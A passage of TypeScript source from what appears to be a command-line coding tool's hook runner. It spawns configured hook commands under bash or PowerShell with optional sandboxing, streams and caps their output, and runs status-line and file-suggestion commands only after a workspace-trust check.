      }) as ChildProcessWithoutNullStreams
    }
  } else if (shellType === 'powershell') {
    const pwshPath = await getCachedPowerShellPath()
    if (!pwshPath) {
      throw new Error(
        `Hook "${hook.command}" has shell: 'powershell' but no PowerShell ` +
          `executable (pwsh or powershell) was found on PATH. Install ` +
          `PowerShell, or remove "shell": "powershell" to use bash.`,
      )
    }
    const psCommand = wrapPowerShellHookWithNoBashAstGuard(
      finalCommand,
      hook,
      hookEvent,
    )
    const psArgs = buildPowerShellArgs(psCommand)
    if (sandboxingEnabled) {
      if (isWindows) {
        // On Windows, invoke the native Windows sandbox argv wrapper with
        // PowerShell directly instead of forcing Git Bash via resolveBashShell().
        const wrapped = await wrapHookCommandSandboxedArgv(psCommand, pwshPath)
        child = spawn(wrapped.argv[0]!, wrapped.argv.slice(1), {
          env: { ...wrapped.env, ...envVars },
          cwd: safeCwd,
          detached: detachChild,
          windowsHide: true,
        }) as ChildProcessWithoutNullStreams
      } else {
        const quotedPs = [pwshPath, ...psArgs].map(posixQuoteArg).join(' ')
        const wrappedPs = await wrapHookCommandSandboxed(quotedPs)
        child = spawn(wrappedPs, [], {
          env: envVars,
          cwd: safeCwd,
          shell: resolveBashShell(),
          detached: detachChild,
          windowsHide: true,
        }) as ChildProcessWithoutNullStreams
      }
    } else {
      child = spawn(pwshPath, psArgs, {
        env: envVars,
        cwd: safeCwd,
        detached: detachChild,
        // Prevent visible console window on Windows (no-op on other platforms)
        windowsHide: true,
      }) as ChildProcessWithoutNullStreams
    }
  } else {
    const commandToRun = sandboxingEnabled
      ? await wrapHookCommandSandboxed(finalCommand)
      : finalCommand
    const resolvedShell = resolveBashShell()
    // Official 2.1.337 (#13 `han` / `kQo` in `chunk-872997pb.js@5789874`):
    // Refuse overlength Windows Git Bash hook commands before spawn so MSYS2
    // cannot silently truncate the command and execute only its prefix.
    if (isWindows && isWindowsBashCommandOverlength(commandToRun)) {
      return buildWindowsOverlengthHookResult(
        hook,
        hookEvent,
        forceSyncExecution,
      )
    }
    // Official 2.1.333 (#305): Windows Git Bash fast start — bypass launcher
    // and outer shell when background probes confirm equivalence.
    let spawnShell: string | boolean = resolvedShell
    let spawnEnv: NodeJS.ProcessEnv = envVars
    let directArgv:
      | { shell: string; args: string[]; env: NodeJS.ProcessEnv }
      | undefined
    if (
      isWindows &&
      typeof resolvedShell === 'string' &&
      !sandboxingEnabled &&
      !hook.async &&
      !hook.asyncRewake
    ) {
      const host = getBootstrapSessionHost()
      const directBash = await withoutGitBashLauncher(host, {
        shell: resolvedShell,
        env: envVars,
      })
      spawnShell = directBash.shell
      spawnEnv = directBash.env
      if (
        directBash.shell !== resolvedShell &&
        !requestPrompt &&
        !forceSyncExecution
      ) {
        directArgv = withoutOuterShell(host, commandToRun, directBash, safeCwd)
      }
    }
    child = (
      directArgv !== undefined
        ? spawn(directArgv.shell, directArgv.args, {
            env: directArgv.env,
            cwd: safeCwd,
            detached: detachChild,
            windowsHide: true,
          })
        : spawn(commandToRun, [], {
            env: spawnEnv,
            cwd: safeCwd,
            shell: spawnShell,
            detached: detachChild,
            // Prevent visible console window on Windows (no-op on other platforms)
            windowsHide: true,
          })
    ) as ChildProcessWithoutNullStreams
  }

  // Hooks use pipe mode — stdout must be streamed into JS so we can parse
  // the first response line to detect async hooks ({"async": true}).
  const hookTaskOutput = new TaskOutput(`hook_${child.pid}`, null)
  const shellCommand = wrapSpawn(child, signal, hookTimeoutMs, hookTaskOutput)
  // Track whether shellCommand ownership was transferred (e.g., to async hook registry)
  let shellCommandTransferred = false
  // Track whether stdin has already been written (to avoid "write after end" errors)
  let stdinWritten = false

  if ((hook.async || hook.asyncRewake) && !forceSyncExecution) {
    const processId = `async_hook_${child.pid}`
    logForDebugging(
      `Hooks: Config-based async hook, backgrounding process ${processId}`,
    )

    // Attach stdin error handler BEFORE writing so an async hook that exits
    // immediately cannot emit an uncaught EPIPE event.
    child.stdin.on('error', err => {
      logForDebugging(
        `Hooks: async hook stdin error (likely exited early): ${errorMessage(err)}`,
      )
    })
    // Write stdin before backgrounding so the hook receives its input.
    // The trailing newline matches the sync path (L1000). Without it,
    // bash `read -r line` returns exit 1 (EOF before delimiter) — the
    // variable IS populated but `if read -r line; then ...` skips the
    // branch. See gh-30509 / CC-161.
    child.stdin.write(jsonInput + '\n', 'utf8')
    child.stdin.end()
    stdinWritten = true

    const scriptCommandForPaths =
      pluginRoot && !isExecForm
        ? finalCommand
            .replace(/\$\{CLAUDE_PLUGIN_ROOT\}/g, () => toHookPath(pluginRoot))
            .replace(/\$\{env:CLAUDE_PLUGIN_ROOT\}/g, () =>
              toHookPath(pluginRoot),
            )
            .replace(/\$\{CLAUDE_PLUGIN_DATA\}/g, () =>
              pluginId ? toHookPath(getPluginDataDir(pluginId)) : '',
            )
            .replace(/\$\{env:CLAUDE_PLUGIN_DATA\}/g, () =>
              pluginId ? toHookPath(getPluginDataDir(pluginId)) : '',
            )
        : finalCommand

    const backgrounded = executeInBackground({
      processId,
      hookId,
      shellCommand,
      asyncResponse: { async: true, asyncTimeout: hookTimeoutMs },
      hookEvent,
      hookName,
      command: hook.command,
      asyncRewake: hook.asyncRewake,
      rewakeMessage: hook.rewakeMessage,
      rewakeSummary: hook.rewakeSummary,
      scriptPaths: isExecForm
        ? [command, ...(execArgs ?? [])]
        : extractCommandScriptPaths(scriptCommandForPaths),
      pluginId,
    })
    if (backgrounded) {
      return {
        stdout: '',
        stderr: '',
        output: '',
        status: 0,
        backgrounded: true,
      }
    }
  }

  let stdout = ''
  let stderr = ''
  let output = ''
  let lastDataAt = 0

  // Set up output data collection with explicit UTF-8 encoding
  child.stdout.setEncoding('utf8')
  child.stderr.setEncoding('utf8')

  let initialResponseChecked = false

  let asyncResolve:
    | ((result: {
        stdout: string
        stderr: string
        output: string
        status: number
      }) => void)
    | null = null
  const childIsAsyncPromise = new Promise<HookCommandResult>(resolve => {
    asyncResolve = resolve
  })

  // Track trimmed prompt-request lines we processed so we can strip them
  // from final stdout by content match (no index tracking → no index drift)
  const processedPromptLines = new Set<string>()
  // Serialize async prompt handling so responses are sent in order
  let promptChain = Promise.resolve()
  // Line buffer for detecting prompt requests in streaming output
  let lineBuffer = ''

  // Official 2.1.332/333 (#14, #235): kill runaway StatusLine hooks over 1 MB,
  // cap accumulated stdout/stderr/output via appendBoundedHookOutput, and yield
  // the event loop once output exceeds 1 MB so endless hook prints never freeze.
  const killRunawayStatusLine = () => {
    if (hookEvent === 'StatusLine' && output.length > STATUS_LINE_MAX_CHARS) {
      stdout = ''
      stderr = ''
      output = ''
      child.stdout.removeListener('data', collectStdout).destroy()
      child.stderr.removeListener('data', collectStderr).destroy()
      void shellCommand.kill()
    }
  }
  const yieldStreamIfLarge = (stream: NodeJS.ReadableStream) => {
    if (output.length > STREAM_BACKPRESSURE_CHARS) {
      stream.pause()
      setImmediate(() => {
        stream.resume()
      })
    }
  }

  const collectStdout = (data: string) => {
    lastDataAt = Date.now()
    stdout = appendBoundedHookOutput(stdout, data)
    output = appendBoundedHookOutput(output, data)
    killRunawayStatusLine()
    yieldStreamIfLarge(child.stdout)

    // When requestPrompt is provided, parse stdout line-by-line for prompt requests
    if (requestPrompt) {
      lineBuffer += data
      const lines = lineBuffer.split('\n')
      lineBuffer = lines.pop() ?? '' // last element is an incomplete line

      for (const line of lines) {
        const trimmed = line.trim()
        if (!trimmed) continue

        try {
          const parsed = jsonParse(trimmed)
          const validation = promptRequestSchema().safeParse(parsed)
          if (validation.success) {
            processedPromptLines.add(trimmed)
            logForDebugging(
              `Hooks: Detected prompt request from hook: ${trimmed}`,
            )
            // Chain the async handling to serialize prompt responses
            const promptReq = validation.data
            const reqPrompt = requestPrompt
            promptChain = promptChain.then(async () => {
              try {
                const response = await reqPrompt(promptReq)
                child.stdin.write(jsonStringify(response) + '\n', 'utf8')
              } catch (err) {
                logForDebugging(`Hooks: Prompt request handling failed: ${err}`)
                // User cancelled or prompt failed — close stdin so the hook
                // process doesn't hang waiting for input
                child.stdin.destroy()
              }
            })
          }
        } catch {
          // Not JSON, just a normal line
        }
      }
    }

    // Check for async response on first line of output. The async protocol is:
    // hook emits {"async":true,...} as its FIRST line, then its normal output.
    // Avoid O(N^2) firstLineOf(stdout) scans while streaming large non-JSON lines.
    if (!initialResponseChecked) {
      const hasNewline = data.includes('\n')
      if (!hasNewline && !data.includes('}')) return
      const firstLine = firstLineOf(stdout).trim()
      if (!firstLine.includes('}')) {
        initialResponseChecked = hasNewline
        return
      }
      initialResponseChecked = true
      logForDebugging(`Hooks: Checking first line for async: ${firstLine}`)
      try {
        const parsed = jsonParse(firstLine)
        logForDebugging(
          `Hooks: Parsed initial response: ${jsonStringify(parsed)}`,
        )
        if (isAsyncHookJSONOutput(parsed) && !forceSyncExecution) {
          const processId = `async_hook_${child.pid}`
          logForDebugging(
            `Hooks: Detected async hook, backgrounding process ${processId}`,
          )

          const backgrounded = executeInBackground({
            processId,
            hookId,
            shellCommand,
            asyncResponse: parsed,
            hookEvent,
            hookName,
            command: hook.command,
            pluginId,
          })
          if (backgrounded) {
            shellCommandTransferred = true
            asyncResolve?.({
              stdout,
              stderr,
              output,
              status: 0,
            })
          }
        } else if (isAsyncHookJSONOutput(parsed) && forceSyncExecution) {
          logForDebugging(
            `Hooks: Detected async hook but forceSyncExecution is true, waiting for completion`,
          )
        } else {
          logForDebugging(
            `Hooks: Initial response is not async, continuing normal processing`,
          )
        }
      } catch (e) {
        logForDebugging(`Hooks: Failed to parse initial response as JSON: ${e}`)
      }
    }
  }
  const collectStderr = (data: string) => {
    lastDataAt = Date.now()
    stderr = appendBoundedHookOutput(stderr, data)
    output = appendBoundedHookOutput(output, data)
    killRunawayStatusLine()
    yieldStreamIfLarge(child.stderr)
  }
  child.stdout.on('data', collectStdout)
  child.stderr.on('data', collectStderr)

  const stopProgressInterval = startHookProgressInterval({
    hookId,
    hookName,
    hookEvent,
    getOutput: async () => ({ stdout, stderr, output }),
  })

  let stdoutEnded = false
  let stderrEnded = false
  let stdioClosedWithoutEnd = false
  const stdoutEndPromise = new Promise<void>(resolve => {
    child.stdout.once('end', () => {
      stdoutEnded = true
      resolve()
    })
    child.stdout.once('close', () => {
      if (!stdoutEnded) stdioClosedWithoutEnd = true
      resolve()
    })
  })
  const stderrEndPromise = new Promise<void>(resolve => {
    child.stderr.once('end', () => {
      stderrEnded = true
      resolve()
    })
    child.stderr.once('close', () => {
      if (!stderrEnded) stdioClosedWithoutEnd = true
      resolve()
    })
  })

  // Write to stdin, making sure to handle EPIPE errors that can happen when
  // the hook command exits before reading all input.
  // Note: EPIPE handling is difficult to set up in testing since Bun and Node
  // have different behaviors.
  // TODO: Add tests for EPIPE handling.
  // Skip if stdin was already written (e.g., by config-based async hook path)
  const stdinWritePromise = stdinWritten
    ? Promise.resolve()
    : new Promise<void>((resolve, reject) => {
        child.stdin.on('error', err => {
          // When requestPrompt is provided, stdin stays open for prompt responses.
          // EPIPE errors from later writes (after process exits) are expected -- suppress them.
          if (!requestPrompt) {
            reject(err)
          } else {
            logForDebugging(
              `Hooks: stdin error during prompt flow (likely process exited): ${err}`,
            )
          }
        })
        // Explicitly specify UTF-8 encoding to ensure proper handling of Unicode characters
        child.stdin.write(jsonInput + '\n', 'utf8')
        // When requestPrompt is provided, keep stdin open for prompt responses
        if (!requestPrompt) {
          child.stdin.end()
        }
        resolve()
      })

  // Create promise for child process error
  const childErrorPromise = new Promise<never>((_, reject) => {
    child.on('error', reject)
  })

  // Create promise for child process close - but only resolve after streams end
  // to ensure all output has been collected
  const childClosePromise = new Promise<HookCommandResult>(resolve => {
    child.on('exit', code => {
      const aborted = signal.aborted
      void waitForHookStreams(
        Promise.all([stdoutEndPromise, stderrEndPromise]),
        () => lastDataAt,
      ).then(() => {
        child.stdout.removeListener('data', collectStdout)
        child.stderr.removeListener('data', collectStderr)
        // Strip lines we processed as prompt requests so parseHookOutput
        // only sees the final hook result. Content-matching against the set
        // of actually-processed lines means prompt JSON can never leak
        // through (fail-closed), regardless of line positioning.
        const finalStdout =
          processedPromptLines.size === 0
            ? stdout
            : stdout
                .split('\n')
                .filter(line => !processedPromptLines.has(line.trim()))
                .join('\n')

        resolve({
          stdout: finalStdout,
          stderr,
          output,
          status: code ?? 1,
          aborted,
          ...(code !== null && { exitedNormally: true }),
          ...(!(stdoutEnded && stderrEnded) && { stdioIncomplete: true }),
          ...(stdioClosedWithoutEnd && { stdioClosedWithoutEnd: true }),
        })
      })
    })
  })

  // Race between stdin write, async detection, and process completion
  try {
    if (shouldEmitDiag) {
      logForDiagnosticsNoPII('info', 'hook_spawn_started', {
        hook_event_name: hookEvent,
        index: hookIndex,
      })
    }
    await Promise.race([stdinWritePromise, childErrorPromise])

    // Wait for any pending prompt responses before resolving
    const result = await Promise.race([
      childIsAsyncPromise,
      childClosePromise,
      childErrorPromise,
    ])
    // Ensure all queued prompt responses have been sent
    await promptChain
    diagExitCode = result.status
    diagAborted = result.aborted ?? false
    return result
  } catch (error) {
    // Handle errors from stdin write or child process
    const code = getErrnoCode(error)
    diagExitCode = 1

    if (code === 'EPIPE') {
      logForDebugging(
        'EPIPE error while writing to hook stdin (hook command likely closed early)',
      )
      const errMsg =
        'Hook command closed stdin before hook input was fully written (EPIPE)'
      return {
        stdout: '',
        stderr: errMsg,
        output: errMsg,
        status: 1,
      }
    } else if (code === 'ABORT_ERR') {
      diagAborted = true
      return {
        stdout: '',
        stderr: 'Hook cancelled',
        output: 'Hook cancelled',
        status: 1,
        aborted: true,
      }
    } else {
      // densable 2.1.246 kwe: spawn-fail uses the resolved argv (plugin
      // vars already substituted above), so Y(err) shows the real path
      // instead of a literal ${CLAUDE_PLUGIN_ROOT}.
      const errorMsg = errorMessage(error)
      logForDebugging(
        `Hook command failed to spawn (${hookName}): ${errorMsg}`,
        { level: 'error' },
      )
      const errOutput = `Error occurred while executing hook command: ${errorMsg}`
      return {
        stdout: '',
        stderr: errOutput,
        output: errOutput,
        status: 1,
        spawnFailed: true,
      }
    }
  } finally {
    if (shouldEmitDiag) {
      logForDiagnosticsNoPII('info', 'hook_spawn_completed', {
        hook_event_name: hookEvent,
        index: hookIndex,
        duration_ms: Date.now() - diagStartMs,
        exit_code: diagExitCode,
        aborted: diagAborted,
      })
    }
    stopProgressInterval()
    // Clean up stream resources unless ownership was transferred (e.g., to async hook registry)
    if (!shellCommandTransferred) {
      shellCommand.cleanup()
    }
    // Clean up sandbox artifacts (e.g. bwrap mount-point files on Linux)
    if (usedSandbox) {
      SandboxManager.cleanupAfterCommand()
    }
  }
}

/**
 * Execute status line command if configured
 * @param statusLineInput The structured status input that will be converted to JSON
 * @param signal Optional AbortSignal to cancel hook execution
 * @param timeoutMs Optional timeout in milliseconds for hook execution
 * @returns The status line text to display, or undefined if no command configured
 */
export async function executeStatusLineCommand(
  statusLineInput: StatusLineCommandInput,
  signal?: AbortSignal,
  timeoutMs: number = 5000, // Short timeout for status line
  logResult: boolean = false,
  storageV5?: unknown,
): Promise<string | undefined> {
  // Check if all hooks (including statusLine) are disabled by managed settings
  if (shouldDisableAllHooksIncludingManaged()) {
    return undefined
  }

  // SECURITY: ALL hooks require workspace trust in interactive mode
  // This centralized check prevents RCE vulnerabilities for all current and future hooks
  if (shouldSkipHookDueToTrust()) {
    logForDebugging(
      `Skipping StatusLine command execution - workspace trust not accepted`,
    )
    return undefined
  }

  // When disableAllHooks is set in non-managed settings, only managed statusLine runs
  // (non-managed settings cannot disable managed commands, but non-managed commands are disabled)
  let statusLine
  if (shouldAllowManagedHooksOnly()) {
    statusLine = getSettingsForSource('policySettings')?.statusLine
  } else {
    statusLine = getSettings_DEPRECATED()?.statusLine
  }

  if (!statusLine || statusLine.type !== 'command') {
    return undefined
  }

  // Use provided signal or create a default one
  const abortSignal = signal || AbortSignal.timeout(timeoutMs)

  try {
    // Convert status input to JSON
    const jsonInput = jsonStringify(statusLineInput)

    const result = await execCommandHook(
      statusLine,
      'StatusLine',
      'statusLine',
      jsonInput,
      abortSignal,
      randomUUID(),
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      storageV5 ?? getPinnedStorageV5(),
    )

    if (result.aborted) {
      return undefined
    }

    // For successful hooks (exit code 0), use stdout
    if (result.status === 0) {
      // Trim and split output into lines, then join with newlines
      const output = result.stdout
        .trim()
        .split('\n')
        .flatMap(line => line.trim() || [])
        .join('\n')

      if (output) {
        if (logResult) {
          logForDebugging(
            `StatusLine [${statusLine.command}] completed with status ${result.status}`,
          )
        }
        return output
      }
    } else if (logResult) {
      logForDebugging(
        `StatusLine [${statusLine.command}] completed with status ${result.status}`,
        { level: 'warn' },
      )
    }

    return undefined
  } catch (error) {
    logForDebugging(`Status hook failed: ${error}`, { level: 'error' })
    return undefined
  }
}

/**
 * Execute file suggestion command if configured
 * @param fileSuggestionInput The structured input that will be converted to JSON
 * @param signal Optional AbortSignal to cancel hook execution
 * @param timeoutMs Optional timeout in milliseconds for hook execution
 * @returns Array of file paths, or empty array if no command configured
 */
export async function executeFileSuggestionCommand(
  fileSuggestionInput: FileSuggestionCommandInput,
  signal?: AbortSignal,
  timeoutMs: number = 5000, // Short timeout for typeahead suggestions
  storageV5?: unknown,
): Promise<string[]> {
  // Check if all hooks are disabled by managed settings
  if (shouldDisableAllHooksIncludingManaged()) {
    return []
  }

  // SECURITY: ALL hooks require workspace trust in interactive mode
  // This centralized check prevents RCE vulnerabilities for all current and future hooks
  if (shouldSkipHookDueToTrust()) {
    logForDebugging(
      `Skipping FileSuggestion command execution - workspace trust not accepted`,
    )
    return []
  }

  // When disableAllHooks is set in non-managed settings, only managed fileSuggestion runs
  // (non-managed settings cannot disable managed commands, but non-managed commands are disabled)
  let fileSuggestion
  if (shouldAllowManagedHooksOnly()) {
    fileSuggestion = getSettingsForSource('policySettings')?.fileSuggestion
  } else {
    fileSuggestion = getSettings_DEPRECATED()?.fileSuggestion
  }

  if (!fileSuggestion || fileSuggestion.type !== 'command') {
    return []
  }

  // Use provided signal or create a default one
  const abortSignal = signal || AbortSignal.timeout(timeoutMs)

  try {
    const jsonInput = jsonStringify(fileSuggestionInput)

    const hook = { type: 'command' as const, command: fileSuggestion.command }

    const result = await execCommandHook(
      hook,
      'FileSuggestion',
      'FileSuggestion',
      jsonInput,
      abortSignal,
      randomUUID(),
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      storageV5 ?? getPinnedStorageV5(),
    )

    if (result.aborted || result.status !== 0) {
      return []
    }

    return result.stdout
      .split('\n')
      .map(line => line.trim())
      .filter(Boolean)
  } catch (error) {
    logForDebugging(`File suggestion helper failed: ${error}`, {
      level: 'error',
    })
    return []
  }
}
